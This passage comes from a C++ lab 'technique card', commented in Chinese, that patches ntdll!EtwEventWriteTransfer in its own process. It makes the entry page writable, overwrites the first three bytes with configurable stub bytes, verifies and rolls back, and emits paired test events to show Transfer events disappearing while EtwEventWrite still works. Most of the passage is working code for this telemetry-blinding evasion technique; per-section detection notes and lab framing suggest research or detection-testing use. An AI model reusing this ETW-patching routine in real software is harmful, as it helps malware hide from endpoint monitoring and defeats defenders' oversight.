        throw PatchError(1, "E_ARG", "verify_provider_guid must be a 36-char UUID");
    cfg.guid = parsed_guid;
    if (trigger_text == "transfer") cfg.trigger_full = false;
    else if (trigger_text == "full") cfg.trigger_full = true;
    else throw PatchError(1, "E_ARG", "trigger_path must be transfer or full");
    // 6) 校验完成后更新日志阈值；未知 JSON 字段只记一次计数告警，不打印字段名与值。
    g_log_level = cfg.log_level;
    emit_log(kLogInfo, "INFO", "config.loaded", 0,
             "config loaded: log_level=" + cfg.log_level_name + " patch=" + cfg.patch_hex +
             " guid=" + cfg.guid_text +
             " trigger_path=" + (cfg.trigger_full ? "full" : "transfer") +
             " hold_ms=" + std::to_string(cfg.hold_ms) +
             " json_loaded=" + (json_loaded ? "1" : "0") +
             " selftest=" + (cfg.selftest ? "1" : "0"));
    if (unknown_fields > 0)
        emit_log(kLogWarn, "WARN", "config.unknown", 0,
                 "ignored unknown config fields count=" + std::to_string(unknown_fields));
    return cfg;
}
```
条件：见卡头前提；本段另需配置路径可访问或可明确返回错误；`<PATCH_BYTES>` 必须为恰好 3 字节十六进制，`<VERIFY_PROVIDER_GUID>` 必须为 36 字符标准 UUID，`--trigger-path` 只接受 `transfer` 或 `full`。
检测/噪声：配置读取只产生文件读取审计（若存在），`config.loaded`/`config.unknown`/`config.default_missing` 为本程序自产 `stderr` 日志；不加载模块、不改内存、不触发 ETW 事件。

### 7. 模块路径、PE 节表映射与磁盘导出表定位

本段实现磁盘 PE 解析与模块范围校验辅助：`file_bounds`/`read_u32` 做边界安全检查，`is_within_module` 用已加载模块 DOS/NT 头确认指针落在 `SizeOfImage` 内，`module_is_system32_ntdll` 比对已加载模块完整路径与 System32 `ntdll.dll`，`rva_to_offset` 按节表把 RVA 映射为文件偏移，`find_export_in_file` 遍历导出目录名称表定位目标导出并识别 forwarder 字符串。所有读取先验证文件内偏移，不依赖结构体直接强转磁盘缓冲。

```cpp
// EtwEventWriteTransfer补丁.cpp 第 7/11 段：模块路径、PE 节表映射与磁盘导出表定位
// file_bounds：检查文件内偏移 off 起 need 字节是否越界；输入偏移、需求与总长，返回布尔值。
bool file_bounds(size_t off, size_t need, size_t total) {
    return off <= total && need <= total - off;
}
// read_u32：从镜像字节缓冲指定偏移读取小端 DWORD；越界返回 false。
bool read_u32(const std::vector<uint8_t>& img, size_t off, DWORD& v) {
    if (!file_bounds(off, sizeof(DWORD), img.size())) return false;
    std::memcpy(&v, img.data() + off, sizeof(DWORD));
    return true;
}
// is_within_module：解析已加载模块 PE 头并判断 ptr 是否落在 [base, base+SizeOfImage) 内。
bool is_within_module(HMODULE mod, const void* ptr, size_t* out_size = nullptr) {
    if (!mod || !ptr) return false;
    const uint8_t* base = reinterpret_cast<const uint8_t*>(mod);
    auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(base);
    // 先核对 DOS 签名与 e_lfanew 合理范围，避免越界读取 NT 头。
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0 || dos->e_lfanew > 0x10000)
        return false;
    auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE ||
        nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    if (out_size) *out_size = nt->OptionalHeader.SizeOfImage;
    // 以 SizeOfImage 为界判断导出地址是否仍在 ntdll 映像范围内。
    ULONG_PTR lo = reinterpret_cast<ULONG_PTR>(mod);
    ULONG_PTR p = reinterpret_cast<ULONG_PTR>(ptr);
    return p >= lo && p < lo + nt->OptionalHeader.SizeOfImage;
}
// module_is_system32_ntdll：比对已加载模块完整路径与 System32\ntdll.dll（大小写不敏感）。
bool module_is_system32_ntdll(HMODULE mod) {
    wchar_t path[MAX_PATH] = {};
    DWORD n = GetModuleFileNameW(mod, path, MAX_PATH);
    if (n == 0 || n >= MAX_PATH) return false;
    wchar_t sysdir[MAX_PATH] = {};
    if (GetSystemDirectoryW(sysdir, MAX_PATH) == 0) return false;
    std::wstring expected = std::wstring(sysdir) + L"\\" + kNtdllName;
    return _wcsicmp(path, expected.c_str()) == 0;
}
// rva_to_offset：把 PE 镜像 RVA 按节表映射为文件偏移；仅接受落在原始数据范围内的 RVA。
bool rva_to_offset(const std::vector<uint8_t>& img, DWORD rva, size_t& off) {
    if (!file_bounds(0, sizeof(IMAGE_DOS_HEADER), img.size())) return false;
    IMAGE_DOS_HEADER dos{};
    std::memcpy(&dos, img.data(), sizeof(dos));
    if (dos.e_magic != IMAGE_DOS_SIGNATURE || dos.e_lfanew <= 0) return false;
    size_t nt_off = static_cast<size_t>(dos.e_lfanew);
    if (!file_bounds(nt_off, sizeof(IMAGE_NT_HEADERS64), img.size())) return false;
    IMAGE_NT_HEADERS64 nt{};
    std::memcpy(&nt, img.data() + nt_off, sizeof(nt));
    if (nt.Signature != IMAGE_NT_SIGNATURE ||
        nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    // 节表紧随可选头之后；逐节查找包含该 RVA 且仍在原始数据内的位置。
    DWORD count = nt.FileHeader.NumberOfSections;
    size_t sec_off = nt_off + 4 + sizeof(IMAGE_FILE_HEADER) + nt.FileHeader.SizeOfOptionalHeader;
    for (DWORD i = 0; i < count; ++i) {
        size_t cur = sec_off + static_cast<size_t>(i) * sizeof(IMAGE_SECTION_HEADER);
        if (!file_bounds(cur, sizeof(IMAGE_SECTION_HEADER), img.size())) return false;
        IMAGE_SECTION_HEADER sec{};
        std::memcpy(&sec, img.data() + cur, sizeof(sec));
        if (rva >= sec.VirtualAddress) {
            DWORD delta = rva - sec.VirtualAddress;
            if (delta < sec.SizeOfRawData) {
                size_t pos = static_cast<size_t>(sec.PointerToRawData) + delta;
                if (!file_bounds(pos, 1, img.size())) return false;
                off = pos;
                return true;
            }
        }
    }
    return false;
}
// find_export_in_file：解析磁盘 PE 导出目录与名称表，按名称查找函数 RVA；识别 forwarder 字符串。
bool find_export_in_file(const std::vector<uint8_t>& img, const char* name,
                         DWORD& func_rva, bool& is_forwarder) {
    func_rva = 0;
    is_forwarder = false;
    if (!file_bounds(0, sizeof(IMAGE_DOS_HEADER), img.size())) return false;
    IMAGE_DOS_HEADER dos{};
    std::memcpy(&dos, img.data(), sizeof(dos));
    if (dos.e_magic != IMAGE_DOS_SIGNATURE || dos.e_lfanew <= 0) return false;
    size_t nt_off = static_cast<size_t>(dos.e_lfanew);
    if (!file_bounds(nt_off, sizeof(IMAGE_NT_HEADERS64), img.size())) return false;
    IMAGE_NT_HEADERS64 nt{};
    std::memcpy(&nt, img.data() + nt_off, sizeof(nt));
    if (nt.Signature != IMAGE_NT_SIGNATURE ||
        nt.OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return false;
    // 导出目录在数据目录第 0 项；RVA 或大小任一为 0 表示没有导出表。
    IMAGE_DATA_DIRECTORY dir = nt.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (dir.VirtualAddress == 0 || dir.Size == 0) return false;
    size_t exp_off = 0;
    if (!rva_to_offset(img, dir.VirtualAddress, exp_off)) return false;
    if (!file_bounds(exp_off, sizeof(IMAGE_EXPORT_DIRECTORY), img.size())) return false;
    IMAGE_EXPORT_DIRECTORY exp{};
    std::memcpy(&exp, img.data() + exp_off, sizeof(exp));
    if (exp.NumberOfNames == 0 || exp.NumberOfFunctions == 0) return false;
    size_t names_off = 0, ords_off = 0, funcs_off = 0;
    if (!rva_to_offset(img, exp.AddressOfNames, names_off) ||
        !rva_to_offset(img, exp.AddressOfNameOrdinals, ords_off) ||
        !rva_to_offset(img, exp.AddressOfFunctions, funcs_off)) return false;
    // 三张表按数量计算字节范围，全部核对后再逐项访问。
    if (!file_bounds(names_off, static_cast<size_t>(exp.NumberOfNames) * sizeof(DWORD), img.size()) ||
        !file_bounds(ords_off, static_cast<size_t>(exp.NumberOfNames) * sizeof(WORD), img.size()) ||
        !file_bounds(funcs_off, static_cast<size_t>(exp.NumberOfFunctions) * sizeof(DWORD), img.size()))
        return false;
    // 逐个导出名比较：先确认名称在文件内有 NUL 结尾，再与目标名比较。
    for (DWORD i = 0; i < exp.NumberOfNames; ++i) {
        DWORD name_rva = 0;
        if (!read_u32(img, names_off + static_cast<size_t>(i) * sizeof(DWORD), name_rva)) return false;
        size_t name_off = 0;
        if (!rva_to_offset(img, name_rva, name_off) || name_off >= img.size()) return false;
        const char* p = reinterpret_cast<const char*>(img.data() + name_off);
        if (std::memchr(p, 0, img.size() - name_off) == nullptr) return false;
        if (std::strcmp(p, name) != 0) continue;
        // 名称序号表项为 16 位 ordinal 索引，指向 AddressOfFunctions 中的函数 RVA。
        WORD ord = 0;
        std::memcpy(&ord, img.data() + ords_off + static_cast<size_t>(i) * sizeof(WORD), sizeof(ord));
        if (ord >= exp.NumberOfFunctions) return false;
        DWORD fn = 0;
        if (!read_u32(img, funcs_off + static_cast<size_t>(ord) * sizeof(DWORD), fn)) return false;
        func_rva = fn;
        // 函数 RVA 落在导出目录区间内表示转发字符串（forwarder），不是真实代码地址。
        is_forwarder = fn >= dir.VirtualAddress && fn < dir.VirtualAddress + dir.Size;
        return true;
    }
    return false;
}
```
条件：见卡头前提；本段另需磁盘 System32 `ntdll.dll` 可读且为 PE32+ 映像；仅做内存与文件字节解析，不修改模块或文件。
检测/噪声：无独立行为，随主流程（磁盘副本校验与导出解析）触发；文件读取产生只读访问审计，不改变 `ntdll` 内存页或 ETW 会话。

### 8. 入口页基线校验与代码字节写入/回滚

本段实现补丁写入的核心：`PageInfo` 记录入口所在区域，`resolve_export` 解析 `GetProcAddress` 结果并确认地址仍在 `ntdll` 映像内，`query_executable_page` 用 `VirtualQuery` 核对 `MEM_COMMIT`/`MEM_IMAGE`/可执行/非 GUARD 并记录基线保护，`write_code_bytes` 按“`VirtualProtect` 改 RWX → 写入 → 按 `old` 还原 → `FlushInstructionCache` → 回读字节 → 核对页保护”的顺序写入，`apply_patch` 在写入失败时用保存的原字节尝试回滚，`restore_patch` 负责正常收尾写回原字节。权限类错误映射 `E_PERM`（退出 4），回读/保护校验失败映射 `E_VERIFY`（退出 3），其余系统错误映射 `E_INTERNAL`（退出 2）。

```cpp
// EtwEventWriteTransfer补丁.cpp 第 8/11 段：入口页基线校验与代码字节写入/回滚
// PageInfo：目标导出入口所在内存区域基线，供写前后保护校验与日志使用。
struct PageInfo {
    ULONG_PTR base = 0;
    SIZE_T region_size = 0;
    DWORD protect = 0;
};
// resolve_export：GetProcAddress 解析 ntdll 导出并确认返回地址仍位于 ntdll 映像内。
bool resolve_export(HMODULE mod, const char* name, void** out, std::string& why) {
    if (!mod || !name || !out) { why = "invalid argument"; return false; }
    FARPROC p = GetProcAddress(mod, name);
    if (!p) { why = "export not found"; return false; }
    void* addr = reinterpret_cast<void*>(p);
    // 落到 ntdll 映像外说明导出被转发或劫持，不把它当作 ntdll 代码入口。
    if (!is_within_module(mod, addr)) { why = "export address outside ntdll image"; return false; }
    *out = addr;
    return true;
}
// query_executable_page：VirtualQuery 核对入口为 MEM_COMMIT+MEM_IMAGE+可执行页，记录基线保护。
void query_executable_page(HMODULE mod, void* target, PageInfo& info) {
    if (!is_within_module(mod, target))
        throw PatchError(3, "E_VERIFY", "export address is outside ntdll image");
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQuery(target, &mbi, sizeof(mbi)) != sizeof(mbi))
        throw PatchError(2, "E_INTERNAL", "VirtualQuery failed: " + win_err(GetLastError()));
    if (mbi.State != MEM_COMMIT || mbi.Type != MEM_IMAGE)
        throw PatchError(3, "E_VERIFY", "target page is not committed MEM_IMAGE");
    // 目标地址必须完整落在 VirtualQuery 返回的同一区域内，避免跨区误改保护。
    ULONG_PTR a = reinterpret_cast<ULONG_PTR>(target);
    ULONG_PTR b = reinterpret_cast<ULONG_PTR>(mbi.BaseAddress);
    if (a < b || a - b >= mbi.RegionSize)
        throw PatchError(3, "E_VERIFY", "target address outside queried region");
    // 排除 GUARD/NOACCESS，并要求基础保护为四种可执行值之一。
    if (mbi.Protect & (PAGE_GUARD | PAGE_NOACCESS))
        throw PatchError(3, "E_VERIFY", "target page is guarded or no-access");
    DWORD p = mbi.Protect & 0xFF;
    if (p != PAGE_EXECUTE && p != PAGE_EXECUTE_READ &&
        p != PAGE_EXECUTE_READWRITE && p != PAGE_EXECUTE_WRITECOPY)
        throw PatchError(3, "E_VERIFY", "target page is not executable");
    info.base = b;
    info.region_size = mbi.RegionSize;
    info.protect = mbi.Protect;
}
// write_code_bytes：改页为 RWX→写入字节→按 old 还原保护→FlushInstructionCache→回读与保护校验。
void write_code_bytes(void* addr, const uint8_t* bytes, size_t len, DWORD baseline) {
    DWORD old_protect = 0;
    if (!VirtualProtect(addr, len, PAGE_EXECUTE_READWRITE, &old_protect)) {
        DWORD e = GetLastError();
        if (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS)
            throw PatchError(4, "E_PERM", "VirtualProtect(PAGE_EXECUTE_READWRITE) denied: " + win_err(e));
        throw PatchError(2, "E_INTERNAL", "VirtualProtect(PAGE_EXECUTE_READWRITE) failed: " + win_err(e));
    }
    // old_protect 是改保护前页属性；与查询基线不符时仍按 old_protect 还原并记录基线。
    emit_log(kLogDebug, "DEBUG", "patch.protect", 0,
             "page set PAGE_EXECUTE_READWRITE: old=" + hex_u32(old_protect) +
             " baseline=" + hex_u32(baseline));
    // 写入字节并加写内存屏障，防止编译器把后续调用重排到写入之前。
    std::memcpy(addr, bytes, len);
    _ReadWriteBarrier();
    DWORD tmp = 0;
    if (!VirtualProtect(addr, len, old_protect, &tmp)) {
        DWORD e = GetLastError();
        if (e == ERROR_ACCESS_DENIED || e == ERROR_NOACCESS)
            throw PatchError(4, "E_PERM", "VirtualProtect restore denied: " + win_err(e));
        throw PatchError(2, "E_INTERNAL", "VirtualProtect restore failed: " + win_err(e));
    }
    // 按操作约定在恢复保护后刷新当前进程指令缓存，然后回读核验。
    if (!FlushInstructionCache(GetCurrentProcess(), addr, len))
        throw PatchError(2, "E_INTERNAL", "FlushInstructionCache failed: " + win_err(GetLastError()));
    uint8_t readback[8] = {};
    if (len > sizeof(readback)) throw PatchError(3, "E_VERIFY", "internal patch length exceeds buffer");
    std::memcpy(readback, addr, len);
    if (std::memcmp(readback, bytes, len) != 0)
        throw PatchError(3, "E_VERIFY", "read-back bytes differ from written bytes");
    // 再查一次页保护，确认已回到 old_protect 而非停留在 RWX。
    MEMORY_BASIC_INFORMATION mbi{};
    if (VirtualQuery(addr, &mbi, sizeof(mbi)) != sizeof(mbi) ||
        (mbi.Protect & 0xFF) != (old_protect & 0xFF))
        throw PatchError(3, "E_VERIFY", "page protection not restored to old value");
}
// apply_patch：把 <PATCH_BYTES> 写入入口；写入/校验失败时在仍持有原字节的前提下尝试回滚。
void apply_patch(void* addr, const uint8_t patch[kPatchLen],
                 const uint8_t original[kPatchLen], DWORD baseline) {
    try {
        write_code_bytes(addr, patch, kPatchLen, baseline);
    } catch (...) {
        // 失败时若入口已不再等于原字节（可能已部分写入），先用保存的原字节恢复。
        uint8_t current[kPatchLen] = {};
        std::memcpy(current, addr, kPatchLen);
        if (std::memcmp(current, original, kPatchLen) != 0) {
            try {
                write_code_bytes(addr, original, kPatchLen, baseline);
                emit_log(kLogWarn, "WARN", "patch.rollback", 0,
                         "partial patch rolled back to original bytes", nullptr, kPatchLen);
            } catch (const std::exception&) {
                // 回滚自身失败时只记日志并保留原异常，由上层继续处理退出。
                emit_log(kLogError, "ERROR", "patch.rollback_failed", 3,
                         "rollback after failed apply also failed", "E_VERIFY: rollback failed");
            }
        }
        throw;
    }
}
// restore_patch：把保存的原首 3 字节写回入口并还原保护，用于正常收尾与异常回滚。
void restore_patch(void* addr, const uint8_t original[kPatchLen], DWORD baseline) {
    write_code_bytes(addr, original, kPatchLen, baseline);
}
```
条件：见卡头前提；本段另需 `VirtualProtect` 对自有进程 `ntdll` `.text` 页可执行；写入按页粒度进行，同页相邻函数会短暂处于 RWX；不跨进程、不改磁盘文件。
检测/噪声：`VirtualProtect` 使 `ntdll` 的 `MEM_IMAGE` 代码页短暂变为 `PAGE_EXECUTE_READWRITE` 再恢复，可被 ETW-TI/内核内存事件与页保护轮询观察到；写入后入口 3 字节变为 `<PATCH_BYTES>`，可由内存与磁盘/KnownDlls 副本比对发现；本进程内操作不产生 Sysmon 8/10（无跨进程访问/远程线程）。

### 9. 自备 manifest Provider 注册、Transfer/Write 对照触发与磁盘原字节

本段把磁盘副本与触发路径接到主流程：`read_disk_original_bytes` 读取 System32 `ntdll.dll` 的 PE 导出表取指定导出首 3 字节并识别 forwarder；`register_lab_provider`/`unregister_lab_provider` 用动态解析的 `EtwEventRegister`/`EtwEventUnregister` 管理 `<VERIFY_PROVIDER_GUID>`；`call_transfer_event` 以自备 ActivityId/RelatedActivityId 与 `EVENT_DESCRIPTOR { Id=1, Level=4, Opcode=1, Keyword=0x1 }` 调用 `EtwEventWriteTransfer`（或 `--trigger-path full` 时的 `EtwEventWriteFull`），`call_control_event` 以 `EVENT_DESCRIPTOR { Id=2, Level=4, Keyword=0x1 }` 调用 `EtwEventWrite` 产生对照事件 2。两段事件使用同一个 `RegHandle` 与固定 ASCII 测试标记，便于外部自建会话按事件 Id 区分“Transfer 断档、Write 仍在”。

```cpp
// EtwEventWriteTransfer补丁.cpp 第 9/11 段：Provider 注册、Transfer/Write 对照触发与磁盘原字节
// read_disk_original_bytes：读取 System32\ntdll.dll 磁盘副本的 PE 导出表并取指定导出首 3 字节。
void read_disk_original_bytes(const char* export_name, uint8_t out[kPatchLen], DWORD& export_rva) {
    wchar_t sysdir[MAX_PATH] = {};
    if (GetSystemDirectoryW(sysdir, MAX_PATH) == 0)
        throw PatchError(2, "E_INTERNAL", "GetSystemDirectoryW failed: " + win_err(GetLastError()));
    std::wstring path = std::wstring(sysdir) + L"\\" + kNtdllName;
    std::vector<uint8_t> img;
    DWORD err = 0;
    bool too_big = false;
    if (!read_file_all(path, kMaxNtdllBytes, img, err, too_big)) {
        if (err == ERROR_ACCESS_DENIED) throw PatchError(4, "E_PERM", "disk ntdll access denied");
        if (too_big) throw PatchError(3, "E_VERIFY", "disk ntdll exceeds 64 MiB limit");
        throw PatchError(2, "E_INTERNAL", "read disk ntdll failed: " + win_err(err));
    }
    // 在磁盘导出表中按名称定位目标导出，forwarder 不是可比较的真实代码字节。
    DWORD fn_rva = 0;
    bool fwd = false;
    if (!find_export_in_file(img, export_name, fn_rva, fwd))
        throw PatchError(3, "E_VERIFY", std::string(export_name) + " not found in disk ntdll export table");
    if (fwd) throw PatchError(3, "E_VERIFY", std::string(export_name) + " disk export is a forwarder string");
    // 经节表把导出 RVA 映射到文件偏移并复制首 3 字节。
    size_t off = 0;
    if (!rva_to_offset(img, fn_rva, off) || off + kPatchLen > img.size())
        throw PatchError(3, "E_VERIFY", "cannot map disk export RVA to file bytes");
    std::memcpy(out, img.data() + off, kPatchLen);
    export_rva = fn_rva;
}
// register_lab_provider：用 ntdll!EtwEventRegister 注册自备 manifest Provider，拿不到句柄即失败。
void register_lab_provider(PFN_EtwEventRegister fn, const GUID& guid, EtwRegHandle& reg) {
    reg = 0;
    ULONG status = fn(&guid, nullptr, nullptr, &reg);
    if (status != 0 || reg == 0)
        throw PatchError(3, "E_VERIFY", "EtwEventRegister failed: " + win_err(status));
    emit_log(kLogInfo, "INFO", "provider.registered", 0, "lab manifest provider registered");
}
// unregister_lab_provider：注销自备 Provider；失败只记 WARN，不覆盖先前错误。
void unregister_lab_provider(PFN_EtwEventUnregister fn, EtwRegHandle& reg) {
    if (!fn || !reg) return;
    ULONG status = fn(reg);
    reg = 0;
    // 注销失败不改变主流程结论，只用 WARN/INFO 记录返回状态。
    if (status == 0)
        emit_log(kLogInfo, "INFO", "provider.unregistered", 0, "lab provider unregistered");
    else
        emit_log(kLogWarn, "WARN", "provider.unregistered", 3,
                 "EtwEventUnregister returned " + win_err(status));
}
// call_transfer_event：用自备 Provider 写事件 1（Id=1, Level=4, Opcode=1(START), Keyword=0x1）。
// 默认调用 EtwEventWriteTransfer；--trigger-path full 时调用 EtwEventWriteFull 复现路径错配误判。
void call_transfer_event(PFN_EtwEventTransfer fn_transfer, PFN_EtwEventTransfer fn_full,
                         bool use_full, EtwRegHandle reg, const char* event, const char* phase) {
    PFN_EtwEventTransfer fn = use_full ? fn_full : fn_transfer;
    if (!fn) throw PatchError(3, "E_VERIFY", "transfer event export pointer is null");
    // 事件描述符与自备 manifest 事件 1 对齐；Level/Keyword 非零便于外部会话过滤。
    constexpr EVENT_DESCRIPTOR desc = { 1, 0, 4, 1, 1, 0, 0x1ULL };
    // 固定测试标记，不含真实主机、用户或凭据；事件 1 与事件 2 共用同一标记文本。
    static const char marker[] = "cskf-lab-transfer-event";
    EVENT_DATA_DESCRIPTOR data{};
    data.Ptr = reinterpret_cast<ULONGLONG>(marker);
    data.Size = static_cast<ULONG>(sizeof(marker) - 1);  // 不含结尾 NUL，与 win:AnsiString 一致
    data.Reserved = 0;
    // 显式给出 ActivityId/RelatedActivityId，走 Transfer 事件关联语义。
    ULONG status = fn(reg, &desc, &kLabActivityGuid, &kLabRelatedGuid, 1, &data);
    emit_log(kLogInfo, "INFO", event, 0,
             std::string("event 1 (") + (use_full ? "full" : "transfer") + ") " + phase +
             " returned status=" + hex_u32(status), nullptr,
             static_cast<long long>(data.Size));
    // 无会话监听时该调用也返回 0；非 0 才是句柄/参数/缓冲区异常，直接终止避免误判。
    if (status != 0)
        throw PatchError(3, "E_VERIFY",
                         std::string("event 1 ") + phase + " failed: " + win_err(status));
}
// call_control_event：用同一 RegHandle 经 EtwEventWrite 写事件 2（Id=2），验证独立出口仍在。
void call_control_event(PFN_EtwEventWrite fn, EtwRegHandle reg, const char* phase) {
    if (!fn) throw PatchError(3, "E_VERIFY", "EtwEventWrite pointer is null");
    // 事件 2 与事件 1 的 Level/Keyword 相同，仅 Id 不同，便于外部会话按 Id 分辨两条路径。
    constexpr EVENT_DESCRIPTOR desc = { 2, 0, 4, 1, 1, 0, 0x1ULL };
    static const char marker[] = "cskf-lab-transfer-event";
    EVENT_DATA_DESCRIPTOR data{};
    data.Ptr = reinterpret_cast<ULONGLONG>(marker);
    data.Size = static_cast<ULONG>(sizeof(marker) - 1);
    data.Reserved = 0;
    // EtwEventWrite 不接收 ActivityId/RelatedActivityId，是独立的对照组写入出口。
    ULONG status = fn(reg, &desc, 1, &data);
    emit_log(kLogInfo, "INFO", "trigger.control_event", 0,
             std::string("event 2 (EtwEventWrite) ") + phase +
             " returned status=" + hex_u32(status), nullptr,
             static_cast<long long>(data.Size));
    if (status != 0)
        throw PatchError(3, "E_VERIFY",
                         std::string("event 2 ") + phase + " failed: " + win_err(status));
}
```
条件：见卡头前提；本段另需磁盘 `System32\ntdll.dll` 可读且存在目标导出；自备 Provider GUID 仅用于隔离靶场；`EtwEventRegister`/`EtwEventUnregister`/`EtwEventWriteTransfer`/`EtwEventWrite` 均从当前进程 `ntdll` 动态解析。
检测/噪声：`EtwEventRegister` 在进程内注册自备 GUID 的 Provider，可能在 Provider 注册审计或调用栈中留下痕迹；事件 1/2 在无会话监听时不产生外部可见事件，只有外部自建会话启用该 GUID 且过滤覆盖 Level=4、Keyword=0x1 时才可见；本卡不启停会话、不写 ETL。

### 10. 补丁、前后对照、保持窗口与自动/异常回滚主流程

本段实现 `run_patch`：先确认 `ntdll` 来自 System32，解析 `EtwEventWriteTransfer`（缺失记 `export.absent` 并按 `E_NOT_FOUND` 退出 1）、`EtwEventWrite`（对照组）及按需解析 `EtwEventWriteFull`；随后查询入口页基线、比较内存入口 RVA 与磁盘导出 RVA、读取磁盘与内存首 3 字节，对“已打目标补丁”“与磁盘一致”“疑似 hook/转发”三分支分别处理；注册自备 Provider 后依次触发补丁前、写入补丁、补丁后、可选保持窗口、恢复原字节、恢复后触发，最后注销 Provider。`catch` 在任何失败时优先恢复已写入的代码页原字节并注销 Provider，再向 `main` 重抛受控错误。

```cpp
// EtwEventWriteTransfer补丁.cpp 第 10/11 段：补丁、前后对照、保持窗口与自动/异常回滚主流程
// run_patch：当前进程内定位并校验导出→注册测试 Provider→补丁前后触发→恢复原字节；失败抛 PatchError。
void run_patch(const Config& cfg) {
    // 1) 取已加载 ntdll 并确认来自 System32；GetModuleHandleW 不触发新的加载。
    HMODULE ntdll = GetModuleHandleW(kNtdllName);
    if (!ntdll) throw PatchError(3, "E_VERIFY", "ntdll.dll is not loaded");
    if (!module_is_system32_ntdll(ntdll))
        throw PatchError(3, "E_VERIFY", "ntdll.dll loaded from unexpected path");
    emit_log(kLogInfo, "INFO", "module.loaded", 0, "ntdll.dll loaded from System32");
    // 2) 解析目标导出；缺失时记录并指向其它 ETW 变体卡，不隐式替换导出。
    void* export_addr = nullptr;
    std::string why;
    if (!resolve_export(ntdll, kTargetExport, &export_addr, why)) {
        if (why == "export not found") {
            emit_log(kLogWarn, "WARN", "export.absent", 1,
                     "EtwEventWriteTransfer missing; compare EtwEventWrite/Full/String patch cards",
                     "E_NOT_FOUND: export not found");
            throw PatchError(1, "E_NOT_FOUND", "EtwEventWriteTransfer export not found");
        }
        throw PatchError(3, "E_VERIFY", "export rejected: " + why);
    }
    DWORD export_rva = static_cast<DWORD>(
        reinterpret_cast<ULONG_PTR>(export_addr) - reinterpret_cast<ULONG_PTR>(ntdll));
    emit_log(kLogInfo, "INFO", "export.resolved", 0,
             std::string("EtwEventWriteTransfer resolved rva=") + hex_u32(export_rva));
    // 3) 核对入口所在页：必须是 MEM_IMAGE 可执行页，并记录基线保护供写后校验。
    PageInfo page{};
    query_executable_page(ntdll, export_addr, page);
    emit_log(kLogInfo, "INFO", "query.ok", 0,
             "baseline: Type=MEM_IMAGE Protect=" + hex_u32(page.protect));
    // 4) 读取磁盘与内存原首 3 字节；RVA 不一致或入口字节不一致且非目标补丁时拒绝写入。
    uint8_t disk_orig[kPatchLen] = {};
    DWORD disk_rva = 0;
    read_disk_original_bytes(kTargetExport, disk_orig, disk_rva);
    emit_log(kLogInfo, "INFO", "disk.orig", 0,
             "disk ntdll export bytes=" + bytes_to_hex(disk_orig, kPatchLen) +
             " rva=" + hex_u32(disk_rva), nullptr, kPatchLen);
    uint8_t original[kPatchLen] = {};
    std::memcpy(original, export_addr, kPatchLen);
    emit_log(kLogInfo, "INFO", "mem.orig", 0,
             "in-memory entry bytes=" + bytes_to_hex(original, kPatchLen), nullptr, kPatchLen);
    if (export_rva != disk_rva) {
        emit_log(kLogError, "ERROR", "rva.mismatch", 3,
                 "memory export rva=" + hex_u32(export_rva) + " differs from disk rva=" +
                 hex_u32(disk_rva), "E_VERIFY: forwarded or redirected export");
        throw PatchError(3, "E_VERIFY", "export RVA differs from disk copy; forwarded or redirected");
    }
    // 三种入口状态：已等于目标补丁（幂等跳过）/ 与磁盘一致（可打补丁）/ 其它（疑似 hook 拒绝）。
    bool already = std::memcmp(original, cfg.patch, kPatchLen) == 0;
    if (!already && std::memcmp(original, disk_orig, kPatchLen) != 0) {
        emit_log(kLogError, "ERROR", "hook.reject", 3,
                 "entry bytes differ from disk copy; refuse hooked/unknown prologue: mem=" +
                 bytes_to_hex(original, kPatchLen) + " disk=" + bytes_to_hex(disk_orig, kPatchLen),
                 "E_VERIFY: entry bytes mismatch");
        throw PatchError(3, "E_VERIFY",
                         "entry bytes differ from disk copy; possible hook or misaligned instruction");
    }
    if (already)
        emit_log(kLogWarn, "WARN", "patch.already_patched", 0,
                 "entry already equals configured patch bytes; skipping write");
    // 5) 解析注册/注销与对照导出；对照组 EtwEventWrite 必需，Full 仅在 --trigger-path full 时解析。
    void* reg_ptr = nullptr, *unreg_ptr = nullptr, *ctrl_ptr = nullptr, *full_ptr = nullptr;
    if (!resolve_export(ntdll, "EtwEventRegister", &reg_ptr, why) ||
        !resolve_export(ntdll, "EtwEventUnregister", &unreg_ptr, why) ||
        !resolve_export(ntdll, kControlExport, &ctrl_ptr, why))
        throw PatchError(3, "E_VERIFY", "required ntdll export rejected: " + why);
    if (cfg.trigger_full && !resolve_export(ntdll, kMismatchExport, &full_ptr, why))
        throw PatchError(3, "E_VERIFY", "EtwEventWriteFull rejected: " + why);
    auto pfn_reg = reinterpret_cast<PFN_EtwEventRegister>(reg_ptr);
    auto pfn_unreg = reinterpret_cast<PFN_EtwEventUnregister>(unreg_ptr);
    auto pfn_transfer = reinterpret_cast<PFN_EtwEventTransfer>(export_addr);
    auto pfn_full = reinterpret_cast<PFN_EtwEventTransfer>(full_ptr);
    auto pfn_ctrl = reinterpret_cast<PFN_EtwEventWrite>(ctrl_ptr);
    EtwRegHandle reg = 0;
    bool provider_registered = false, patched = false;
    try {
        // 注册自备测试 Provider；失败不写代码页，直接进入 catch 由外层收尾。
        register_lab_provider(pfn_reg, cfg.guid, reg);
        provider_registered = true;
        // 6) 补丁前触发：事件 1（Transfer 路径）与事件 2（EtwEventWrite 路径）都应进入外部会话。
        call_transfer_event(pfn_transfer, pfn_full, cfg.trigger_full, reg,
                            "trigger.before", "before patch");
        call_control_event(pfn_ctrl, reg, "before patch");
        // 7) 写入补丁；成功后置 patched 标记，使后续失败路径可恢复原字节。
        if (!already) {
            apply_patch(export_addr, cfg.patch, original, page.protect);
            patched = true;
            emit_log(kLogInfo, "INFO", "patch.applied", 0,
                     "stub " + cfg.patch_hex + " written, protection restored and cache flushed",
                     nullptr, kPatchLen);
        }
        // 路径错配演示：补丁目标是 Transfer，但测试事件走 Full，事件 1 不会断档。
        if (cfg.trigger_full)
            emit_log(kLogWarn, "WARN", "path.mismatch", 0,
                     "patch target is EtwEventWriteTransfer but trigger uses EtwEventWriteFull; "
